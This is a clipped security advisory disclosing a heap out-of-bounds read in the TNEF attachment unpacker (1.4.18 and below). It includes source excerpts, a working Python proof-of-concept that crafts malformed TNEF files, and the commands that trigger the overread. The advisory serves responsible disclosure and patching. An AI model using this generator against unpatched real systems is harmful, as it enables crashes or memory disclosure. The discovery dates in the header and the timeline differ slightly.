---
title: TNEF <= 1.4.18 HEAP OUT-OF-BOUNDS READ IN MAPI MIME TAG AND CONTENT ID PRINTING
source: https://www.rcesecurity.com/advisories/cve-2026-137727/
source_host: www.rcesecurity.com
clip_date: 2026-12-28T23:58:18+08:00
trace_id: 64f0c1ad-c5fc-410e-96b2-5cd5c2f90383
content_hash: f5c89aeba3bbfe7c1ec86267180a482922029af4bdf6dd7832b661bedd3b807c
status: synced
tags: []
series: null
feed_source: RCE Security·漏洞研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 44475244-d011-81fb-8337-efc403c61183
ioc:
  cves:
    - CVE-2026-137727
  cwes:
    - CWE-125
  hashes:
    - 55acfac85c93ad3ade36353f2167f34397d9caa6
  domains: []
  tools: []
  techniques: []
---

## ADVISORY INFORMATION

-   **Product**: TNEF
-   **Vendor URL**: [https://github.com/verdammelt/tnef](https://github.com/verdammelt/tnef)
-   **CWE**: Out-of-bounds Read \[CWE-125\]
-   **Date found**: 2026-11-13
-   **Date published**: 2026-12-28
-   **CVSSv4 Score**: 6.9 (CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:L/SC:N/SI:N/SA:N)
-   **CVE**: CVE-2026-137727

## CREDITS

This vulnerability was discovered and researched by Julien Ahrens from RCE Security GmbH.

## VERSIONS AFFECTED

TNEF version 1.4.18 and below

## INTRODUCTION

TNEF is a program for unpacking MIME attachments of type “application/ms-tnef”. This is a Microsoft only attachment. TNEF stands “Transport Neutral Encapsulation Format”. Due to the proliferation of Microsoft Outlook and Exchange mail servers, more and more mail is encapsulated into this format. The TNEF program allows one to unpack the attachments which were encapsulated into the TNEF attachment. Thus alleviating the need to use Microsoft Outlook to view the attachment.

(from the vendor’s homepage)

## VULNERABILITY DETAILS

`file_add_mapi_attrs()` copies MAPI attachment MIME tags and content IDs into buffers sized from the raw property length, without ensuring that the copied string is NUL-terminated. Printing either field with `--list-with-mime-types` or `-v` can read beyond the heap allocation.

An unauthenticated attacker with the ability to supply a TNEF archive to a workflow that displays MIME metadata using `--list-with-mime-types` or `-v` can trigger a heap out-of-bounds read.

In `src/mapi_attr.c:308-322`, `v->len` is left as the raw MAPI length. For ordinary strings `v->len + 1` bytes are allocated and a NUL is appended; for Unicode strings the raw bytes are converted to UTF-8 without updating `v->len`:

```c
v->len = GETINT32(buf+idx);
if (a->type == szMAPI_UNICODE_STRING)
    v->data.buf = (unsigned char*)unicode_to_utf8(v->len, buf+idx);
else {
    v->data.buf = CHECKED_XMALLOC_ADDNULL(unsigned char, v->len);
    memmove(v->data.buf, buf+idx, v->len);
    v->data.buf[v->len] = '\0';
}
```

In `src/file.c:196-207`, exactly `a->values[0].len` bytes are copied into an equally sized buffer for both `MAPI_ATTACH_MIME_TAG` and `MAPI_ATTACH_CONTENT_ID`, discarding any terminator at or beyond that length:

```c
file->mime_type = CHECKED_XMALLOC(char, a->values[0].len);
memmove(file->mime_type, a->values[0].data.buf, a->values[0].len);
```

The content-ID branch performs the same allocation and copy. `src/file.c:159-163` then prints each buffer with `%s`. A valid UTF-16 value consisting of two U+0800 units and a NUL has raw length 6 but decodes to six non-NUL UTF-8 bytes followed by a NUL at index 6; the six-byte destination lacks that terminator. Conversely, a valid ASCII UTF-16 value such as `AB\0` decodes to `AB\0` in a larger raw- `malloc` buffer, so copying the raw six-byte length includes three uninitialized bytes after the NUL.

## PROOF OF CONCEPT

The following Python script generates a TNEF file with a Unicode MIME tag whose raw length does not account for the expanded UTF-8 encoding:

```python
#!/usr/bin/env python3
"""
Generate small TNEF files for MIME tag/content-ID string-copy bugs.

Usage: python3 poc_mapi_metadata_overread.py FIELD ENCODING [output.tnef]

FIELD: mime or content-id
ENCODING: string, string-terminated, unicode-wide, or unicode-ascii
"""

import argparse
from pathlib import Path
import struct


def attr(name, kind, data):
    return (struct.pack("<BHHI", 2, name, kind, len(data))
            + data + struct.pack("<H", sum(data) & 0xFFFF))


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("field", choices=("mime", "content-id"))
    parser.add_argument("encoding", choices=("string", "string-terminated", "unicode-wide", "unicode-ascii"))
    parser.add_argument("output", nargs="?", type=Path)
    args = parser.parse_args()

    name = 0x370E if args.field == "mime" else 0x3712
    if args.encoding == "string":
        kind = 0x001E
        value = b"ABCD"  # Deliberately lacks a NUL inside the stated length.
    elif args.encoding == "string-terminated":
        kind = 0x001E
        value = b"ABC\0"  # Control: the copied bytes include a terminator.
    elif args.encoding == "unicode-wide":
        kind = 0x001F
        value = b"\x00\x08" * 2 + b"\0\0"  # Valid UTF-16: six UTF-8 bytes, then NUL.
    else:
        kind = 0x001F
        value = b"A\x00B\x00\0\0"  # "AB\0", then uninitialized bytes.

    mapi = struct.pack("<IHHII", 1, kind, name, 1, len(value)) + value
    mapi += bytes((-len(value)) & 3)
    payload = (struct.pack("<IH", 0x223E9F78, 0x1234)
               + attr(0x9002, 6, bytes(14))
               + attr(0x8010, 1, b"safe.txt\0")
               + attr(0x9005, 6, mapi))

    output = args.output or Path(f"poc-{args.field}-{args.encoding}.tnef")
    with output.open("xb") as out:
        out.write(payload)
    print(f"Created {output} ({len(payload)} bytes)")


if __name__ == "__main__":
    main()
```

Create the crafted TNEF file and list it with MIME types:

```bash
python3 poc_mapi_metadata_overread.py mime unicode-wide poc-mime-valid.tnef
tnef --list-with-mime-types poc-mime-valid.tnef
```

AddressSanitizer reports a `heap-buffer-overflow`, READ of size 5.

## SOLUTION

Update TNEF to version 1.5.0 which fixes this vulnerability

## REPORT TIMELINE

-   2026-11-16: Discovery of the vulnerability
-   2026-11-16: Sent vulnerability details to project maintainer
-   2026-11-22: Maintainer fixes this vulnerability in commit 55acfac85c93ad3ade36353f2167f34397d9caa6
-   2026-11-27: RedHat (responsible CNA) assigns CVE-2026-137727
-   2026-12-28: Public Disclosure
